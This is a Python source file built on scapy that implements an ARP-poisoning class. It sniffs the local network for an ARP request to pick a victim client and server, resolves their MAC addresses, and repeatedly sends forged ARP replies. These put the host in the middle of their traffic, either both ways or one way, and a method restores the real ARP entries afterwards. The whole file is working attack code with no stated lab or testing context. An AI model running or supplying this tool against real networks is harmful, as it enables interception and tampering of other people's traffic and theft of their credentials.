from scapy.all import ARP, Ether, conf, get_if_hwaddr, sendp, srp, AsyncSniffer
from threading import Event, Thread
from time import sleep

class ArpPoisoner:
    def __init__(self, iface=None):
        self.iface = iface or conf.iface
        self.self_mac = get_if_hwaddr(self.iface)
        self.client_ip = None
        self.server_ip = None
        self.client_mac = None
        self.server_mac = None
        self._stop_event = Event()
        self._thread = None
        self._one_way = False

    def discover_targets(self):
        found = []

        def handler(pkt):
            if ARP in pkt and pkt[ARP].op == 1 and not found:
                self.server_ip = pkt[ARP].pdst
                self.client_ip = pkt[ARP].psrc
                found.append(True)

        sniffer = AsyncSniffer(iface=self.iface, filter="arp", prn=handler)
        sniffer.start()
        while not found:
            sleep(0.5)
        sniffer.stop()

        self.client_mac = self._resolve_mac(self.client_ip)
        self.server_mac = self._resolve_mac(self.server_ip)
        if not self.client_mac or not self.server_mac:
            raise RuntimeError("Could not resolve victim MAC addresses.")

        return self.client_ip, self.server_ip

    def _resolve_mac(self, ip):
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
            iface=self.iface, timeout=2, retry=3, verbose=0
        )
        for _, reply in ans:
            return reply[ARP].hwsrc
        return None

    def start(self, interval=5):
        self._one_way = False
        client_reply = Ether(dst=self.client_mac) / ARP(
            op=2, psrc=self.server_ip, hwsrc=self.self_mac, pdst=self.client_ip, hwdst=self.client_mac
        )
        server_reply = Ether(dst=self.server_mac) / ARP(
            op=2, psrc=self.client_ip, hwsrc=self.self_mac, pdst=self.server_ip, hwdst=self.server_mac
        )

        def loop():
            while not self._stop_event.is_set():
                sendp([client_reply, server_reply], iface=self.iface, verbose=0)
                self._stop_event.wait(interval)

        self._thread = Thread(target=loop, daemon=True)
        self._thread.start()

    def start_one_way(self, poisoned_ip, recipient_ip, interval=5):
        """Poison recipient_ip's ARP entry for poisoned_ip only."""
        self._one_way = True
        self.client_ip = poisoned_ip
        self.server_ip = recipient_ip
        self.client_mac = self._resolve_mac(poisoned_ip)
        self.server_mac = self._resolve_mac(recipient_ip)
        if not self.client_mac or not self.server_mac:
            raise RuntimeError("Could not resolve one-way ARP poison targets.")

        poison_reply = Ether(dst=self.server_mac) / ARP(
            op=2,
            psrc=self.client_ip,
            hwsrc=self.self_mac,
            pdst=self.server_ip,
            hwdst=self.server_mac,
        )

        def loop():
            while not self._stop_event.is_set():
                sendp(poison_reply, iface=self.iface, verbose=0)
                self._stop_event.wait(interval)

        self._stop_event.clear()
        self._thread = Thread(target=loop, daemon=True)
        self._thread.start()

    def stop(self):
        self._stop_event.set()
        if self._thread:
            self._thread.join()
        heal_server = Ether(dst=self.server_mac) / ARP(
            op=2, psrc=self.client_ip, hwsrc=self.client_mac, pdst=self.server_ip, hwdst=self.server_mac
        )
        if self._one_way:
            sendp(heal_server, iface=self.iface, count=3, verbose=0)
        else:
            heal_client = Ether(dst=self.client_mac) / ARP(
                op=2, psrc=self.server_ip, hwsrc=self.server_mac, pdst=self.client_ip, hwdst=self.client_mac
            )
            sendp([heal_client, heal_server], iface=self.iface, count=3, verbose=0)
